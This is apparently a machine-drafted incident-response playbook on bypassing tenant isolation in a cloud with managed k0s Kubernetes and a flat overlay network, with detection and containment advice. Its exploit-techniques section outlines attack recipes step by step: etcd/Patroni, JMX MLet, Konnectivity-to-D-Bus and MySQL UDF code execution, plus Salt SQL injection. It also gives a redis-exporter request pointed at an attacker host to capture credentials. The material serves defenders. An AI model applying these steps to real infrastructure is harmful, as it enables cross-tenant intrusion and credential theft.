---
agent: cloud
version: 1
updated: '2026-11-04'
last_confirmed: '2026-11-04'
sources: 1
claims: 74
single_source_claims: 32
uncited_claims: 42
confidence: low
from_proposal: 20261104-143938.json
---

# Cloud tenant isolation bypass via managed Kubernetes and flat overlay networks

## When it applies
- Multi-tenant cloud provider investigation where a customer gained access to other tenants' resources.
- Managed Kubernetes service (especially k0s-based) allowing privileged pod creation.
- Flat overlay networks (e.g., 100.64.0.0/10) connecting control planes, managed databases, and infrastructure services without tenant segmentation.
- SaltStack or similar centralized infrastructure management in use.

## Core invariant
A flat overlay network means one compromise gives visibility to all managed services. Tenant isolation must be enforced at the network layer, not just the API authorization layer. [4d559924ded051a5-cloud]

## Triage signals
- Privileged pod creation with `hostPID: true`, `hostNetwork: true`, or `privileged: true` securityContext in Kubernetes audit logs, especially in customer-accessible namespaces (not kube-system). [4d559924ded051a5-cloud]
- Service principal or worker-node source IPs appearing in management service logs (VictoriaMetrics, etcd, JMX, redis-exporter, Patroni). [4d559924ded051a5-cloud]
- Unusual SSH access to control plane nodes from worker node IPs. [4d559924ded051a5-cloud]
- Salt master API (port 8000) authentication tokens used from non-management network IPs. [4d559924ded051a5-cloud]
- Bulk queries to metrics/logs APIs (VictoriaMetrics `/api/v1/targets`, VictoriaLogs `/select/logsql/query`) from unexpected sources. [4d559924ded051a5-cloud]

## Investigation path
1. **Identify initial access**: Check Kubernetes audit logs for privileged pod creation. Look for `nsenter` usage in container exec logs—the window from pod creation to node compromise can be seconds. Inspect worker node filesystem for sensitive tokens (Konnectivity, Salt minion keys, kubeconfig). [4d559924ded051a5-cloud]
2. **Map the overlay network**: From compromised control plane or worker, enumerate the overlay network topology (typically 100.64.0.0/10 or similar RFC 6598 range). Query VictoriaMetrics `/api/v1/targets` and VictoriaLogs `/select/logsql/query` to enumerate all tenants' infrastructure. [4d559924ded051a5-cloud]
3. **Check for SSRF primitives**: If Konnectivity or similar tunnel services are present, test for SSRF via DIAL_REQ packets or equivalent. Check for UNIX socket access (D-Bus at `/run/dbus/system_bus_socket`, Docker socket, systemd). D-Bus `org.freedesktop.systemd1.StartTransientUnit` is RCE with minimal privileges. [4d559924ded051a5-cloud]
4. **Hunt for credential leaks in centralized logs**: Search VictoriaLogs, Elasticsearch, or other log aggregators for `BEGIN.*PRIVATE KEY`, `password`, `token`, `secret` across all tenants' logs, especially cloud-init and bootstrap logs. The gap between log ingestion and first malicious SSH with that key is your detection window. [4d559924ded051a5-cloud]
5. **Check management services on overlay network**: For each service type, verify authentication and network ACLs:
   - **etcd**: Check who can PUT to `/v2/keys`. Unauthenticated etcd on port 2379 is full control of managed databases (Patroni configuration, archive_command injection). [4d559924ded051a5-cloud]
   - **JMX Registry** (port 9999): Confirm RMI stub bound to 127.0.0.1 only. Exposure to overlay means RCE via MLet MBean loading. [4d559924ded051a5-cloud]
   - **redis-exporter** (port 9121): Validate that `/scrape` endpoint's `target` parameter is restricted to known Redis instance ranges. Arbitrary target leaks Redis credentials. [4d559924ded051a5-cloud]
   - **PostgreSQL/Patroni**: Check CloudTrail/audit logs for who can modify `archive_command` and database configurations. [4d559924ded051a5-cloud]
6. **Investigate Salt/infrastructure management**: If SaltStack is in use, check for SQL injection or file read in Salt infrastructure. Immediately check the salt-masters table or equivalent credential store for token compromise. Monitor Salt master API (port 8000) for X-Auth-Token usage patterns—tokens should map 1:1 to expected management IPs, not worker nodes or customer VPCs. [4d559924ded051a5-cloud]
7. **Scope cross-tenant access**: Correlate compromised credentials with authentication logs from other tenants' resources. For each stolen key or token, pull its usage history from the time of exposure until containment. [4d559924ded051a5-cloud]
8. **Containment**: Rotate all credentials accessible from the overlay network, enforce network segmentation between tenants, disable privileged pod creation in customer namespaces, and audit all management service authentication. [4d559924ded051a5-cloud]

## Attack chain example (k0s managed Kubernetes)
1. Customer deploys privileged pod with `hostPID: true` → escape to worker node with `nsenter` → find Konnectivity service token on filesystem.
2. Use Konnectivity DIAL_REQ SSRF to reach control plane D-Bus socket → create malicious systemd user service → RCE as `konnectivity-server` user.
3. Exploit OverlayFS kernel vulnerability (cap_setuid persistence on Ubuntu 22.04 with user namespaces) → escalate to root on control plane.
4. Discover flat overlay network (100.64.0.0/10) with eth2 interface → scan and enumerate all managed services.
5. Query VictoriaMetrics and VictoriaLogs → retrieve list of all tenants' control plane hosts and find SSH private keys in cloud-init logs.
6. Access unauthenticated etcd (port 2379) → modify Patroni `archive_command` for managed PostgreSQL → RCE on database hosts.
7. Exploit JMX Registry (port 9999) via MLet MBean → RCE on Kafka hosts.
8. Abuse redis-exporter `/scrape?target=attacker` → leak Redis credentials.
9. SQL injection in Salt pillar script via `some_id` grain → dump salt-masters table with authentication tokens.
10. Use Salt master tokens with X-Auth-Token header → execute arbitrary commands on all minions → full infrastructure control. [4d559924ded051a5-cloud]

## Detection ideas
- **Kubernetes audit logs**: Alert on privileged pod creation with `hostPID`, `hostNetwork`, or `privileged: true` in customer namespaces. Correlate with container exec logs for `nsenter` usage. [4d559924ded051a5-cloud]
- **Network baseline**: Establish expected source IPs for each management service. Alert on overlay network IPs (100.64.x.x) accessing metrics APIs, etcd, JMX, redis-exporter from non-management sources. [4d559924ded051a5-cloud]
- **Credential leak detection**: Continuously scan centralized log stores for SSH keys, tokens, passwords. Alert on new private key appearances in cloud-init or bootstrap logs, then monitor for SSH usage of those keys. [4d559924ded051a5-cloud]
- **etcd audit**: Monitor PUT requests to `/v2/keys/service/*/config` from unexpected source IPs. Alert on `archive_command` or `standby_cluster` parameter changes in Patroni configs. [4d559924ded051a5-cloud]
- **JMX monitoring**: Log JMX Registry connections. Alert on MLet MBean creation or `getMBeansFromURL` invocations with external URLs. [4d559924ded051a5-cloud]
- **redis-exporter**: Monitor `/scrape` endpoint access. Alert when `target` parameter points outside expected Redis IP ranges or non-standard ports. [4d559924ded051a5-cloud]
- **Salt master API**: Track X-Auth-Token usage patterns. Alert when a token is used from IPs outside the management network or when one token rapidly targets multiple different minions. [4d559924ded051a5-cloud]
- **VictoriaMetrics/VictoriaLogs access**: Baseline normal query patterns. Alert on queries from non-monitoring infrastructure, especially queries targeting cloud-init or SSH key keywords. [4d559924ded051a5-cloud]

## Specific exploit techniques

### Konnectivity SSRF to D-Bus RCE
- Konnectivity AgentService accepts DIAL_REQ packets from worker nodes and calls `net.Dial()` with attacker-controlled protocol and address.
- Use custom D-Bus client to reach `/run/dbus/system_bus_socket` via `unix://` protocol.
- Call `org.freedesktop.login1.SetUserLinger` to enable lingering for attacker UID.
- Call `org.freedesktop.systemd1.Manager.StartTransientUnit` to create malicious systemd user service.
- Result: RCE as unprivileged user (e.g., UID 997). [4d559924ded051a5-cloud]

### OverlayFS cap_setuid privilege escalation
- Ubuntu 22.04 with kernel 5.15.x and user namespaces enabled.
- Exploit OverlayFS vulnerability to persist `cap_setuid` capability through namespace manipulation.
- Result: Escalation from unprivileged user to root on control plane. [4d559924ded051a5-cloud]

### Patroni archive_command RCE via etcd
- Unauthenticated etcd on port 2379 exposes Patroni configuration at `/v2/keys/service/pg-cluster/config`.
- Modify `archive_command` to malicious payload.
- Add `standby_cluster` parameter to force immediate archiving.
- Result: RCE on PostgreSQL host; also find S3 credentials for database backups in config. [4d559924ded051a5-cloud]

### JMX MLet MBean RCE
- JMX Registry on port 9999 exposed to overlay network (should be 127.0.0.1 only).
- Create MLet MBean, call `getMBeansFromURL()` with attacker HTTP server.
- Load custom Exec MBean from attacker-controlled JAR.
- Invoke `run()` method for command execution.
- Result: RCE as kafka user or other service identity. [4d559924ded051a5-cloud]

### redis-exporter credential leak
- redis-exporter on port 9121 accepts arbitrary `target` parameter in `/scrape` endpoint.
- Send request: `/scrape?target=attacker-server:6379`.
- Exporter connects to attacker server with its Redis credentials.
- Result: Capture Redis authentication tokens. [4d559924ded051a5-cloud]

### Salt pillar SQL injection
- Custom Salt pillar script `_pillar/somebase.py` uses insecure `query.format()` with minion grains.
- Inject SQL through `some_id` parameter in minion grains.
- Extract `cloudsmth.salt-masters` table containing authentication tokens.
- Result: Tokens for all Salt masters in the cloud. [4d559924ded051a5-cloud]

### MySQL UDF privilege escalation
- Drop and recreate `mysql.user` table to gain admin privileges.
- Inject CRLF into configuration to set `secure_file_priv=` and `plugin_dir`.
- Write malicious UDF library via `SELECT...INTO DUMPFILE`.
- Create `sys_eval` function for RCE.
- Result: RCE as mysql user. [4d559924ded051a5-cloud]

## Pitfalls
- **Network segmentation is not optional**: A flat overlay network with no tenant isolation is a single point of failure. One compromise anywhere gives visibility everywhere.
- **Centralized logs are credential stores**: Treat log aggregators like VictoriaLogs, Elasticsearch, Splunk as high-value targets. They often contain cloud-init logs with private keys.
- **Management services on overlay networks must authenticate**: Unauthenticated etcd, JMX, redis-exporter are RCE primitives when exposed to a flat network.
- **Privileged pods in managed Kubernetes are node access**: If customers can create privileged pods, treat it as customer-controlled root on worker nodes.
- **Salt master token compromise is total infrastructure compromise**: Tokens allow arbitrary command execution on all minions. Protect the salt-masters credential store as you would domain admin hashes.

## Sources
- 4d559924ded051a5-cloud: https://securelist.com/cloud-infrastructure-isolation-bypass/121609/